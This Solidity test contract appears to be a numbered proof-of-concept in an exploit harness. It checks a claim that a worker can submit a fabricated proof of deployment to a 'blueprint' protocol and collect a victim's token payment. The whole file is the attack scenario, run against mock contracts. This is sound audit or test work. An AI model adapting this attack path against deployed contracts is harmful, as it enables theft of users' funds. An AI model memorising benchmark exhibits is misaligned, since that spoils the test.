// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_306_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Admin setup: enable payment token and set costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        // Fund victim and approve protocol
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates agent-with-token request, attacker assigned as private worker
        bytes32 pid = bytes32(uint256(1));
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "base64Proposal", attacker, "serverURL", address(mockToken)
        );

        // Attacker (worker) submits a fabricated proof
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, reqId, "fabricatedProof");

        // Claimed harmful outcome: attacker gains funds from unverified proof
        assertGt(mockToken.balanceOf(attacker), 0, "attacker gained funds");
    }
}
